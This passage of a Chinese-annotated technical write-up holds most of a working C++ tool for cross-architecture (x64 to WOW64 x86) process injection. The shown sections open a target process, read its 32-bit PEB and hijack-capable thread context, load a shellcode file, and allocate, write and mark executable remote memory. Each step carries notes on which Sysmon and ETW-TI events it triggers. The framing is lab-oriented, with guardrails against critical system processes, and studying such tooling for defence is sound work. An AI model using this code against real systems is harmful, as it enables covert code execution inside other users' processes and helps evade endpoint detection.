        if (!fs.isString) throw CardError(3, "E_VERIFY", key + " must be a JSON string");
        return fs.str;  // 允许空串返回给上层按非空约束统一判 E_ARG
    }
    return macroDef;
}
// loadConfig：解析配置路径、读取并校验 JSON 文件层，再合并四个配置字段并设置全局日志阈值；返回 RuntimeConfig。
// 失败分支：默认路径不存在跳过文件层并记 WARN；显式路径不存在 E_ARG(1)；读取拒绝 E_PERM(4)；大小/编码/语法问题 E_JSON(3)；字段问题按 merge* 抛出。
RuntimeConfig loadConfig(const Options& o) {
    const char* envCfg = std::getenv("CSKF_CONFIG"); std::string cfgPath; bool isExplicit = false;
    // 配置入口优先级：--config > CSKF_CONFIG > 编译默认路径；CLI 与 CSKF_CONFIG 都视为显式指定，缺失不可静默跳过。
    if (!o.configPath.empty()) { cfgPath = o.configPath; isExplicit = true; }
    else if (envCfg && *envCfg) { cfgPath = envCfg; isExplicit = true; }
    else cfgPath = CSKF_CONFIG_DEFAULT;
    std::wstring wpath = toWide(cfgPath);
    if (wpath.empty() || wpath.size() > 260) throw CardError(1, "E_ARG", "config path empty or >260 chars");
    HANDLE hRaw = CreateFileW(wpath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    std::string text; ParsedJson pj;
    if (hRaw == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (isExplicit) throw CardError(1, "E_ARG", "explicit config file not found: " + cfgPath);
            emitLog(2, "WARN", "config.default_missing", 0, "default config missing; using defaults/env/cli");
        } else throwWin32(2, "E_INTERNAL", "open config file", e);
    } else {
        HandleGuard hg(hRaw); LARGE_INTEGER sz{};
        if (!GetFileSizeEx(hRaw, &sz)) throwWin32(2, "E_INTERNAL", "GetFileSizeEx config", GetLastError());
        if (sz.QuadPart <= 0 || sz.QuadPart > static_cast<LONGLONG>(kMaxConfigBytes))
            throw CardError(3, "E_JSON", "config size must be 1..1048576 bytes");
        text.assign(static_cast<size_t>(sz.QuadPart), '\0'); DWORD got = 0;
        if (!ReadFile(hRaw, text.data(), static_cast<DWORD>(text.size()), &got, nullptr) || got != text.size())
            throwWin32(2, "E_INTERNAL", "ReadFile config", GetLastError());
        // UTF-8 BOM 不被 RFC 8259 允许出现在本库配置中，与非法 UTF-8 一并归 E_JSON(3)。
        if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
            static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
            throw CardError(3, "E_JSON", "config contains UTF-8 BOM");
        if (!validUtf8(text)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
        MiniJson parser(text, pj);
        if (!parser.parse()) throw CardError(3, "E_JSON", "config JSON syntax invalid or root not object");
    }
    RuntimeConfig c; c.configPath = cfgPath; c.jsonLoaded = !text.empty();
    c.pid = mergeU32("target_pid", "CSKF_TARGET_PID", o.pidArg, pj, CSKF_TARGET_PID_DEFAULT, c.explicitPid);
    c.tid = mergeU32("target_tid", "CSKF_TARGET_TID", o.tidArg, pj, CSKF_TARGET_TID_DEFAULT, c.explicitTid);
    c.shellPath = mergeStr("shellcode_x86_file", "CSKF_SHELLCODE_X86_FILE", o.shellArg, pj, CSKF_SHELLCODE_X86_FILE_DEFAULT);
    c.logLevel = mergeStr("log_level", "CSKF_LOG_LEVEL", o.logLevel, pj, CSKF_LOG_LEVEL_DEFAULT);
    int lvl = levelOf(c.logLevel.c_str());
    if (lvl < 0) throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    if (c.shellPath.empty() || c.shellPath.size() > 260) throw CardError(1, "E_ARG", "shellcode_x86_file length must be 1..260");
    g_logThreshold = lvl;
    if (pj.unknownCount) emitLog(2, "WARN", "config.unknown_field", 0, "ignored unknown JSON fields: count=" + std::to_string(pj.unknownCount));
    return c;
}
```
条件：见卡头前提；默认 `./cskf.json` 不存在时跳过文件层继续合并，显式 `--config` 或 `CSKF_CONFIG` 指向的文件必须存在且可读。
检测/噪声：读取配置文件在注入器本机产生普通文件打开与读（Sysmon 11 不记纯读）；失败分支在打开目标进程之前退出，输出 `fatal` JSONL 日志。

### 6. 本机位数检查、目标进程护栏与 32 位 PEB 读取

本段实现目标侧只读预检函数：`isLocalInjectorX64` 确认本进程不是 WOW64 进程；`openTargetProcess` 按给定掩码打开目标并归类错误；`checkProcessGuardrails` 拦截关键进程（`IsProcessCritical`）与系统关键映像名；`queryWow64Arch` 动态调用 `IsWow64Process2`；`readWow64PebImageBase` 通过 `NtQueryInformationProcess(ProcessWow64Information=26)` 取 `peb32`，再以 64 位地址定位 `peb32+0x08` 做严格 4 字节 `ReadProcessMemory` 读取 32 位 `ImageBaseAddress`。

```cpp
// WOW64跨架构注入.cpp 第 6/13 段：本机位数检查、目标进程护栏与 32 位 PEB 读取
// isLocalInjectorX64：确认当前注入器进程为原生 64 位而非 WOW64 进程；返回 void，若自身处于 WOW64 或查询失败抛 CardError。
void isLocalInjectorX64() {
    BOOL selfWow64 = FALSE;
    if (!IsWow64Process(GetCurrentProcess(), &selfWow64)) throwWin32(2, "E_INTERNAL", "IsWow64Process(self)", GetLastError());
    if (selfWow64) throw CardError(3, "E_VERIFY", "injector itself is a WOW64 process; must run x64 binary");
}
// openTargetProcess：以 accessMask 打开 pid 进程；成功返回进程句柄（调用方负责关闭），失败抛 CardError（PID 不存在 E_NOT_FOUND(1)，权限拒绝 E_PERM(4)）。
HANDLE openTargetProcess(uint32_t pid, DWORD accessMask) {
    if (pid <= 4 || pid == GetCurrentProcessId()) throw CardError(1, "E_ARG", "PID must be >4 and not injector self PID");
    HANDLE h = OpenProcess(accessMask, FALSE, pid);
    if (!h) {
        DWORD e = GetLastError();
        if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_NOT_FOUND", "target PID does not exist: " + std::to_string(pid));
        throwWin32(2, "E_INTERNAL", "OpenProcess failed", e);
    }
    emitLog(1, "INFO", "process.opened", 0, "OpenProcess ok: pid=" + std::to_string(pid) + " access=" + hexU64(accessMask));
    return h;
}
// checkProcessGuardrails：核对目标不是系统关键进程且映像名不在最小系统黑名单内；输入进程句柄（需 QUERY_LIMITED_INFORMATION）与 PID，不通过抛 E_ARG(1)。
void checkProcessGuardrails(HANDLE hProc) {
    BOOL critical = FALSE;
    if (!IsProcessCritical(hProc, &critical)) throwWin32(2, "E_INTERNAL", "IsProcessCritical", GetLastError());
    if (critical) throw CardError(1, "E_ARG", "target is marked IsProcessCritical; refused in lab tool");
    wchar_t path[MAX_PATH] = {}; DWORD len = MAX_PATH;
    if (QueryFullProcessImageNameW(hProc, 0, path, &len)) {  // 查询失败不阻断，已有关键进程与 PID 护栏兜底
        const wchar_t* base = path;
        for (const wchar_t* q = path; *q; ++q) if (*q == L'\\') base = q + 1;
        std::wstring bn; for (const wchar_t* q = base; *q; ++q) bn += (*q >= L'A' && *q <= L'Z') ? static_cast<wchar_t>(*q - L'A' + L'a') : *q;
        // 只对系统关键进程名做护栏拒绝；普通自建 32 位测试 EXE 不会命中。
        if (bn == L"csrss.exe" || bn == L"smss.exe" || bn == L"lsass.exe" || bn == L"winlogon.exe")
            throw CardError(1, "E_ARG", "target image is a protected system binary name; refused");
    }
}
// queryWow64Arch：动态解析并调用 IsWow64Process2；输出 processMachine 与 nativeMachine（16 位机器常量），返回 true 表示目标为 x86 WOW64。
// 失败分支：IsWow64Process2 不存在或返回 FALSE 时抛 CardError(2,"E_INTERNAL")；权限不足已由 OpenProcess 阶段拦截，此处仅防御性记录。
bool queryWow64Arch(HANDLE hProc, uint16_t& processMachine, uint16_t& nativeMachine) {
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    auto fn = k32 ? reinterpret_cast<PFN_IS_WOW64_PROCESS2>(GetProcAddress(k32, "IsWow64Process2")) : nullptr;
    if (!fn) throw CardError(2, "E_INTERNAL", "IsWow64Process2 export not found (requires Win10 1703+)");
    USHORT pm = 0, nm = 0;
    if (!fn(hProc, &pm, &nm)) throwWin32(2, "E_INTERNAL", "IsWow64Process2 failed", GetLastError());
    processMachine = static_cast<uint16_t>(pm); nativeMachine = static_cast<uint16_t>(nm);
    return processMachine == kMachineI386;  // IMAGE_FILE_MACHINE_I386 (0x014C) 才是 WOW64 x86；原生 x64 的 processMachine 为 UNKNOWN(0)
}
// readWow64PebImageBase：取目标 32 位 PEB 地址并从 peb32+0x08 读取 4 字节 ImageBaseAddress；输出 peb32 与 32 位映像基址，不返回 BOOL。
// 失败分支：NtQueryInformationProcess 非成功 NTSTATUS 抛 E_VERIFY(3)（STATUS_ACCESS_DENIED 抛 E_PERM(4)）；peb32 无效或 ReadProcessMemory 短读抛 E_VERIFY(3)。
void readWow64PebImageBase(HANDLE hProc, uint64_t& peb32Out, uint32_t& imageBase32Out) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto ntq = ntdll ? reinterpret_cast<PFN_NT_QUERY_INFO>(GetProcAddress(ntdll, "NtQueryInformationProcess")) : nullptr;
    if (!ntq) throw CardError(2, "E_INTERNAL", "NtQueryInformationProcess export not found in ntdll");
    ULONG_PTR peb32 = 0; ULONG retLen = 0;  // x64 调用方 ULONG_PTR 为 8 字节，内核写回低 32 位 PEB 基址
    // ProcessWow64Information=26，第四参长度 sizeof(peb32)=8；NTSTATUS <0 表示失败。
    NTSTATUS st = ntq(hProc, kInfoClassWow64, &peb32, static_cast<ULONG>(sizeof(peb32)), &retLen);
    if (st < 0) {
        if (static_cast<uint32_t>(st) == 0xC0000022u) throw CardError(4, "E_PERM", "NtQueryInformationProcess access denied (0xC0000022)");
        throw CardError(3, "E_VERIFY", "NtQueryInformationProcess(ProcessWow64Information) failed: NTSTATUS=" + hexU64(static_cast<uint32_t>(st)));
    }
    if (peb32 == 0 || static_cast<uint64_t>(peb32) >= kFourGb)
        throw CardError(3, "E_VERIFY", "WOW64 PEB pointer null or outside 32-bit range: " + hexU64(static_cast<uint64_t>(peb32)));
    // 远程地址参数按 64 位表达式定位 peb32+0x08，但传输长度固定为 4 字节，写入本地 uint32_t（避免读 8 字节串到 Ldr 字段）。
    uint32_t imageBase32 = 0; SIZE_T got = 0;
    LPCVOID remoteAddr = reinterpret_cast<LPCVOID>(static_cast<uint64_t>(peb32) + kPeb32ImageBaseOffset);
    if (!ReadProcessMemory(hProc, remoteAddr, &imageBase32, 4, &got))
        throwWin32(3, "E_VERIFY", "ReadProcessMemory at peb32+0x08", GetLastError());
    if (got != 4 || imageBase32 == 0)
        throw CardError(3, "E_VERIFY", "PEB32 ImageBaseAddress short read or zero: read_bytes=" + std::to_string(got));
    peb32Out = static_cast<uint64_t>(peb32); imageBase32Out = imageBase32;
}
```
条件：见卡头前提；`readWow64PebImageBase` 另需 `PROCESS_VM_READ`（`0x10`）与 `PROCESS_QUERY_INFORMATION`（`0x400`）权限；`--inspect-only` 在非 WOW64 目标上不调用 `readWow64PebImageBase`。
检测/噪声：`OpenProcess` 产生 Sysmon 10（`GrantedAccess` 为 `0x143A` 或 `0x1410`）与 ETW-TI `NtOpenProcess`；`IsProcessCritical`/`QueryFullProcessImageNameW`/`IsWow64Process2`/`NtQueryInformationProcess`/`ReadProcessMemory` 为只读查询，可能出现在 ETW-TI `NtQueryInformationProcess`/`NtReadVirtualMemory` 记录中，不修改目标内存。
### 7. 文件系统/注册表视角换算、Sysnative 路径与重定向开关探针

本段实现四个纯字符串/本机探针函数：`mapSystem32ForWow64Target` 把路径中的 `\System32` 分量换算为 WOW64 目标实际看到的 `\SysWOW64`（保留 `\Sysnative` 不变）；`mapRegistryForWow64Target` 把 `HKLM\Software` 键前缀映射到 `WOW6432Node` 视图（防重复叠加）；`buildSysnativePath` 生成 32 位 WOW64 调用方可用于访问原生 64 位 `System32` 的 `\Sysnative\` 虚拟路径字符串；`probeFsRedirectionInSelf` 在本 x64 进程内调用一次 `Wow64DisableWow64FsRedirection` 验证其对本进程无效（若意外成功立即 Revert 恢复）。

```cpp
// WOW64跨架构注入.cpp 第 7/13 段：文件系统/注册表视角换算、Sysnative 路径与重定向开关探针
// mapSystem32ForWow64Target：把逻辑路径中的 System32 目录分量改写为目标 WOW64 视角的 SysWOW64；输入路径字符串，返回换算后字符串，无失败分支。
// 选择理由：SysWOW64 与 System32 均为 8 个字符（含前导反斜杠各 9 字符），等长替换不移动后续偏移；显式含 \Sysnative\ 的路径不改动。
std::string mapSystem32ForWow64Target(const std::string& path) {
    std::string low = lowerAscii(path), out = path;
    if (low.find("\\sysnative\\") != std::string::npos) return out;  // Sysnative 明确请求原生 64 位目录，不能再改 SysWOW64
    const std::string needle = "\\system32";  // 长度 9：\ + System32(8)
    size_t pos = low.find(needle);
    while (pos != std::string::npos) {
        size_t after = pos + needle.size();
        if (after == low.size() || low[after] == '\\') out.replace(pos, needle.size(), "\\SysWOW64");  // 只换路径分量，不误伤 System32Old 之类目录名
        pos = low.find(needle, pos + needle.size());  // 等长替换，low 与 out 下标保持一一对应
    }
    return out;
}
// mapRegistryForWow64Target：把 HKLM\Software 或其后代子键换算为 32 位注册表视图 HKLM\Software\WOW6432Node；已是 WOW6432Node 或非 HKLM\Software 前缀则原样返回。
std::string mapRegistryForWow64Target(const std::string& key) {
    const std::string root = "HKLM\\Software", wow = "\\WOW6432Node";
    std::string low = lowerAscii(key);
    // 前缀必须落在根键边界（结尾或紧跟反斜杠），避免把 HKLM\SoftwareOld 误判为 HKLM\Software。
    bool rootMatch = (low.size() >= root.size() && low.compare(0, root.size(), lowerAscii(root)) == 0 &&
        (low.size() == root.size() || low[root.size()] == '\\'));
    bool already32 = (low.size() >= root.size() + wow.size() && low.compare(root.size(), wow.size(), lowerAscii(wow)) == 0);
    if (rootMatch && !already32) return std::string("HKLM\\Software\\WOW6432Node") + key.substr(root.size());
    return key;  // HKCU\Software 常规键不做 WOW6432Node 映射；Classes 等共享键规则见正文说明
}
// buildSysnativePath：为 32 位 WOW64 调用方把 \System32 分量改写为 \Sysnative\ 虚拟别名路径；输入 System32 路径，返回字符串（仅构造字符串，不访问磁盘）。
// 注意：Sysnative 只在 WOW64 进程内由重定向器解析，x64 进程或磁盘上并不存在该目录；非 System32 目录的 64 位 helper 不需要此函数。
std::string buildSysnativePath(const std::string& system32Path) {
    std::string low = lowerAscii(system32Path), out; const std::string needle = "\\system32";
    size_t last = 0, pos = low.find(needle);
    while (pos != std::string::npos) {
        size_t after = pos + needle.size();
        if (after == low.size() || low[after] == '\\') {
            out.append(system32Path, last, pos - last); out += "\\Sysnative";  // Sysnative 为 9 字符，直接字符串拼接避免等长假设
            last = after;
        }
        pos = low.find(needle, after);
    }
    out.append(system32Path, last, std::string::npos); return out;
}
// probeFsRedirectionInSelf：在当前进程调用线程上测试 Wow64DisableWow64FsRedirection 的效果并恢复原状态；返回 API 是否报告成功。
// 本卡为 x64 进程，预期返回 FALSE（不改变任何文件系统重定向状态）；该设置是 per-thread 的且不影响注册表，不能用来远程改变目标视角。
bool probeFsRedirectionInSelf() {
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    auto dis = k32 ? reinterpret_cast<PFN_FS_REDIR>(GetProcAddress(k32, "Wow64DisableWow64FsRedirection")) : nullptr;
    auto rev = k32 ? reinterpret_cast<PFN_FS_REDIR_REVERT>(GetProcAddress(k32, "Wow64RevertWow64FsRedirection")) : nullptr;
    if (!dis) { emitLog(2, "WARN", "selftest.fs_redir_probe", 0, "Wow64DisableWow64FsRedirection export not found; skipped"); return false; }
    BOOL oldVal = FALSE; SetLastError(0);
    BOOL ok = dis(&oldVal); DWORD err = GetLastError();  // 先保存 GetLastError 再调用其它 API
    bool reverted = false;
    if (ok && rev) { reverted = (rev(oldVal) != FALSE); }  // 防御分支：若意外成功立即恢复原值，避免污染本线程文件视图
    emitLog(1, "INFO", "selftest.fs_redir_probe", 0,
        std::string("Wow64DisableWow64FsRedirection in x64 process: ok=") + (ok ? "1" : "0") +
        " expected_ok=0 (WOW64 process only, per-thread, FS-only; not registry) err=" + winErr(err) +
        (ok ? std::string(" revert_attempted=") + (reverted ? "1" : "0") : std::string("")));
    return ok != FALSE;
}
```
条件：见卡头前提；前三个换算函数为纯字符串运算，不访问注册表或磁盘；`probeFsRedirectionInSelf` 只在当前 x64 进程调用线程上试调系统 API 并立即恢复可能的改动。
检测/噪声：字符串换算不产生任何事件；`probeFsRedirectionInSelf` 在 x64 进程中预期返回 `FALSE`，若产生遥测仅为普通系统调用记录，不打开目标句柄、不改注册表或系统文件。

### 8. 模块视图观测、TID 归属核验与线程挂起守卫

本段实现三项上下文前置能力：`observeWow64Modules` 用带 `TH32CS_SNAPMODULE32` 的 Toolhelp 快照统计目标 32 位 `SysWOW64` 模块（只读、非致命）；`verifyThreadOwnership` 用线程快照确认 `<TARGET_TID>` 存在且属于 `<TARGET_PID>`，并拒绝当前线程 TID；`SuspendGuard` 保证每次成功 `SuspendThread` 最终恰好退回一次挂起计数（不干扰其它持有者已有的挂起状态）。

```cpp
// WOW64跨架构注入.cpp 第 8/13 段：模块视图观测、TID 归属核验与线程挂起守卫
// observeWow64Modules：用 TH32CS_SNAPMODULE|TH32CS_SNAPMODULE32 快照只读枚举目标模块，统计路径含 SysWOW64 的模块数并写日志；非致命观测，失败只记 WARN。
void observeWow64Modules(uint32_t pid) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        emitLog(2, "WARN", "modules.observed", 0, "module snapshot unavailable (non-fatal): " + winErr(GetLastError()));
        return;
    }
    HandleGuard hs(snap); MODULEENTRY32W me{}; me.dwSize = sizeof(me);
    size_t total = 0, wow64Sys = 0;  // 模块总数与路径落在 SysWOW64 的模块数
    if (Module32FirstW(snap, &me)) {
        do {
            ++total; std::wstring wp(me.szExePath);
            // 宽字符路径转窄字节做 ASCII 子串查找；SysWOW64 为纯 ASCII 不受代码页影响。
            std::string narrow; for (wchar_t c : wp) narrow += (c < 128) ? static_cast<char>(c) : '?';
            if (lowerAscii(narrow).find("\\syswow64\\") != std::string::npos) ++wow64Sys;
        } while (Module32NextW(snap, &me));
    }
    // TH32CS_SNAPMODULE 不加 SNAPMODULE32 时 x64 调用方常只看 64 位视图；本卡两者都带。
    emitLog(1, "INFO", "modules.observed", 0, "Toolhelp module view (incl 32-bit): total=" +
        std::to_string(total) + " syswow64_path_modules=" + std::to_string(wow64Sys) +
        " (WOW64 process also maps 64-bit ntdll/wow64*.dll)");
}
// verifyThreadOwnership：用 Toolhelp 线程快照核对 tid 存在且 th32OwnerProcessID==pid，并拒绝本程序当前线程；不符抛 CardError，不修改线程状态。
void verifyThreadOwnership(uint32_t pid, uint32_t tid) {
    if (tid == 0 || tid == GetCurrentThreadId()) throw CardError(1, "E_ARG", "TID must be non-zero and not injector current thread");
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) throwWin32(2, "E_INTERNAL", "CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD)", GetLastError());
    HandleGuard hs(snap); THREADENTRY32 te{}; te.dwSize = sizeof(te);
    bool found = false, ownerOk = false;
    if (Thread32First(snap, &te)) {
        do {
            if (te.th32ThreadID == tid) { found = true; ownerOk = (te.th32OwnerProcessID == pid); break; }
        } while (Thread32Next(snap, &te));
    }
    // 快照到 OpenThread 之间仍有 TID 退出/复用竞态，仅限操作者自建靶场进程并在短时间窗口内使用。
    if (!found || !ownerOk)
        throw CardError(3, "E_VERIFY", "TID " + std::to_string(tid) + " not found in PID " + std::to_string(pid));
}
// SuspendGuard：单次挂起计数守卫；构造时约定调用方已完成一次成功 SuspendThread，析构或 resume() 只把本程序加的这一次计数退回去。
struct SuspendGuard {
    HANDLE hThread; bool pending;
    explicit SuspendGuard(HANDLE h) : hThread(h), pending(true) {}
    // resume：显式执行一次 ResumeThread 并关闭守卫标记；返回 true 表示恢复成功或无需恢复，返回 false 表示调用失败。
    bool resume() noexcept {
        if (!pending) return true;
        DWORD r = ResumeThread(hThread);
        if (r == static_cast<DWORD>(-1)) return false;  // 保持 pending=true，析构时会再兜底尝试一次
        pending = false; return true;  // 只退一次计数：若原计数>0（别人挂起过），线程仍保持原挂起态
    }
    // 析构兜底：异常抛出时若尚未恢复则调用 ResumeThread；析构绝不抛异常，失败仅写 WARN 日志提示终止靶进程。
    ~SuspendGuard() {
        try {
            if (pending && ResumeThread(hThread) == static_cast<DWORD>(-1))
                emitLog(2, "WARN", "rollback.forced", 3, "ResumeThread failed in guard; do not reuse target process");
        } catch (...) {}
    }
};
```
条件：见卡头前提；本段另需目标可被 Toolhelp 快照读取（受保护/PPL 进程快照或线程打开可能失败），`SuspendGuard` 仅作用于调用方已通过 `OpenThread` 打开的自有靶进程线程。
检测/噪声：Toolhelp 模块/线程快照内部走 `NtQuerySystemInformation` 或进程句柄查询（依 Windows 版本），通常不单独产生 Sysmon 事件；不产生 `OpenThread` 写权限请求与 `SuspendThread` 调用。
### 9. `Wow64GetThreadContext`/`Wow64SetThreadContext` 上下文演示与非 WOW64 错误探针

本段实现清单中的 32 位上下文接口调用。`contextRoundtripWow64` 先核对 TID 归属，再以 `0x001A` 打开线程、短暂挂起后执行 `Wow64GetThreadContext`（`ContextFlags = WOW64_CONTEXT_CONTROL`）读取 `Eip/Esp`，再用 `Wow64SetThreadContext` **原值回写同一组 `Eip/Esp`**（拷贝完整结构体保留段选择子，只置 `ContextFlags` 并显式保持 `Eip/Esp` 不变），最后只恢复一次挂起计数。`probeNonWow64ContextError` 专用于非 WOW64 目标：不挂起线程，以只读 `THREAD_GET_CONTEXT`（`0x0008`）打开后实际调用一次 `Wow64GetThreadContext`，验证它返回 `FALSE` 且 `GetLastError() == ERROR_INVALID_PARAMETER`（87）。

```cpp
// WOW64跨架构注入.cpp 第 9/13 段：Wow64 上下文读取/原值回写与非 WOW64 错误探针
// contextRoundtripWow64：对 <TARGET_TID> 执行 WOW64_CONTEXT_CONTROL 读取与 Eip/Esp 原值回写并恢复旧挂起计数；输入 PID/TID，无返回值。
// 失败分支：任何读取/写回/恢复异常在抛出前由 SuspendGuard 兜底 ResumeThread 一次；Eip 被刻意保持不变，因此不劫持目标控制流。
void contextRoundtripWow64(uint32_t pid, uint32_t tid) {
    verifyThreadOwnership(pid, tid);  // 防止 PID/TID 拼接错位导致挂起别的进程线程
    HANDLE htRaw = OpenThread(kThreadAccessCtx, FALSE, tid);  // 0x001A = GET|SET_CONTEXT|SUSPEND_RESUME
    if (!htRaw) {
        DWORD e = GetLastError();
        if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_NOT_FOUND", "thread TID no longer exists: " + std::to_string(tid));
        throwWin32(2, "E_INTERNAL", "OpenThread(0x1A) failed", e);
    }
    HandleGuard ht(htRaw);
    DWORD prev = SuspendThread(ht.h);
    if (prev == static_cast<DWORD>(-1)) throwWin32(2, "E_INTERNAL", "SuspendThread failed", GetLastError());
    // 记录进入前挂起计数，供教学日志判读：prev>0 表示目标线程原本就被其它持有者挂起。
    SuspendGuard sg(ht.h);  // 此后任何异常抛出都会退回本次挂起
    emitLog(0, "DEBUG", "context.wow64_read", 0, "thread suspended for WOW64 context read: prev_suspend_count=" + std::to_string(prev));
    WOW64_CONTEXT ctx{}; ctx.ContextFlags = WOW64_CONTEXT_CONTROL;  // 0x00010001：覆盖 Eip/Esp/Eflags/段选择子
    SetLastError(0);
    if (!Wow64GetThreadContext(ht.h, &ctx)) {
        DWORD e = GetLastError();
        if (e == ERROR_INVALID_PARAMETER)  // 87：目标线程不在 WOW64 环境（或上下文标志非法）
            throw CardError(3, "E_VERIFY", "Wow64GetThreadContext returned ERROR_INVALID_PARAMETER (87)");
        throwWin32(3, "E_VERIFY", "Wow64GetThreadContext failed", e);
    }
    uint32_t origEip = ctx.Eip, origEsp = ctx.Esp;  // 32 位 DWORD 字段，不使用 64 位 Rip/Rsp
    emitLog(1, "INFO", "context.wow64_read", 0, "Wow64GetThreadContext ok: eip=" + hexU64(origEip) + " esp=" + hexU64(origEsp));
    WOW64_CONTEXT writeCtx = ctx;  // 从完整读回结构复制以保留合法 SegCs/SegSs，避免零段选择子
    writeCtx.ContextFlags = WOW64_CONTEXT_CONTROL; writeCtx.Eip = origEip; writeCtx.Esp = origEsp;  // 原值回写不改控制流
    if (!Wow64SetThreadContext(ht.h, &writeCtx))
        throwWin32(3, "E_VERIFY", "Wow64SetThreadContext roundtrip failed", GetLastError());
    emitLog(1, "INFO", "context.wow64_writeback", 0, "Wow64SetThreadContext roundtrip ok: eip=" + hexU64(origEip) + " esp=" + hexU64(origEsp) + " unchanged=1");
    if (!sg.resume()) throw CardError(2, "E_INTERNAL", "ResumeThread failed after context roundtrip");
}
// probeNonWow64ContextError：在非 WOW64 目标上演示 Wow64GetThreadContext 返回 FALSE 与 ERROR_INVALID_PARAMETER(87)，随后抛 E_VERIFY(3) 终止非 WOW64 流程。
// 输入 PID/TID，无返回；只申请 THREAD_GET_CONTEXT 且不挂起线程（接口在读取寄存器前即按目标机器类型拒绝参数）。
void probeNonWow64ContextError(uint32_t pid, uint32_t tid) {
    verifyThreadOwnership(pid, tid);
    HANDLE htRaw = OpenThread(THREAD_GET_CONTEXT, FALSE, tid);  // 0x0008：只读上下文权限，不申请写与挂起权
    if (!htRaw) throwWin32(4, "E_PERM", "OpenThread(THREAD_GET_CONTEXT) for probe failed", GetLastError());
    HandleGuard ht(htRaw);
    WOW64_CONTEXT ctx{}; ctx.ContextFlags = WOW64_CONTEXT_CONTROL;
    SetLastError(0);
    BOOL ok = Wow64GetThreadContext(ht.h, &ctx); DWORD e = GetLastError();
    bool expected = (!ok && e == ERROR_INVALID_PARAMETER);  // 清单契约：非 WOW64 目标应返回 FALSE + ERROR_INVALID_PARAMETER(87)
    emitLog(expected ? 1 : 2, expected ? "INFO" : "WARN", "context.non_wow64_error", expected ? 0 : 3,
        std::string("non-WOW64 target Wow64GetThreadContext: ok=") + (ok ? "1(unexpected)" : "0") + " err=" + winErr(e));
    if (expected) throw CardError(3, "E_VERIFY", "target is not WOW64: Wow64GetThreadContext failed with ERROR_INVALID_PARAMETER (87) as expected");
    throw CardError(3, "E_VERIFY", "target is not WOW64; Wow64GetThreadContext outcome differed from ERROR_INVALID_PARAMETER contract");
}
```
条件：见卡头前提；`contextRoundtripWow64` 仅用于已确认的 WOW64 目标，目标线程在调用瞬间须可打开且未被退出；`probeNonWow64ContextError` 只在 `--inspect-only` 确认 `processMachine != IMAGE_FILE_MACHINE_I386` 后调用。
检测/噪声：`OpenThread` 不产生 Sysmon 10，但 `SuspendThread`/`ResumeThread` 与 `Wow64GetThreadContext`/`Wow64SetThreadContext`（底层对应 `NtSuspendThread`/`NtGetContextThread`/`NtSetContextThread`）可被 EDR 内核回调与 ETW-TI 捕获；只原值回写 `Eip`，因此线程 `Rip/Eip` 不发生跳变，内存扫描器不会因上下文改写产生非模块 RIP。

### 10. 32 位载荷文件读取与低 4GB 远程 RX 缓冲准备

本段完成「不创建线程前」的远程内存准备。`loadShellcodeX86` 读取 `<SHELLCODE_X86_FILE>`，限制 1 B–16 MiB 并拒绝 `MZ` 开头的 PE 文件；`isValidWow64CodeRange` 统一检查基址非空、基址 `< 4 GB` 且 `size` 不跨越 4 GB 边界；`prepareRemoteRxBuffer` 执行 `VirtualAllocEx(PAGE_READWRITE)` → 低 4GB 断言 → `WriteProcessMemory`（核对写入字节数）→ `VirtualProtectEx(PAGE_EXECUTE_READ)` → `FlushInstructionCache`，任何一步失败都在**尚未创建任何远程线程**的前提下 `VirtualFreeEx` 释放缓冲后再抛异常，绝不留下半初始化可执行页。

```cpp
// WOW64跨架构注入.cpp 第 10/13 段：32 位载荷文件读取与低 4GB 远程 RX 缓冲准备
// loadShellcodeX86：读取 <SHELLCODE_X86_FILE> 原始字节到 out；输入路径字符串（1..260 字符），输出字节向量，失败抛 CardError 且清空 out。
// 限制：文件大小 1 B–16 MiB（D02 <SHELLCODE_FILE> 约束），不得以 'MZ' 开头（PE 映像不是位置无关 shellcode）；不打印载荷内容。
void loadShellcodeX86(const std::string& path, std::vector<BYTE>& out) {
    out.clear();
    std::wstring wp = toWide(path);
    if (wp.empty() || wp.size() > 260) throw CardError(1, "E_ARG", "shellcode_x86_file path empty or >260 chars");
    HANDLE hRaw = CreateFileW(wp.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hRaw == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
            throw CardError(1, "E_NOT_FOUND", "shellcode_x86_file not found");
        throwWin32(2, "E_INTERNAL", "open shellcode_x86_file", e);
    }
    HandleGuard hf(hRaw); LARGE_INTEGER sz{};
    if (!GetFileSizeEx(hRaw, &sz)) throwWin32(2, "E_INTERNAL", "GetFileSizeEx payload", GetLastError());
    if (sz.QuadPart < 1 || sz.QuadPart > static_cast<LONGLONG>(kMaxShellcodeBytes))
        throw CardError(1, "E_ARG", "shellcode size must be 1 byte .. 16 MiB");
    out.resize(static_cast<size_t>(sz.QuadPart)); DWORD got = 0;
    if (!ReadFile(hRaw, out.data(), static_cast<DWORD>(out.size()), &got, nullptr) || got != out.size()) {
        out.clear(); throwWin32(2, "E_INTERNAL", "ReadFile payload", GetLastError());
    }
    if (out.size() >= 2 && out[0] == 'M' && out[1] == 'Z') {  // PE 文件头 MZ 说明拿成了 PE 而非 shellcode
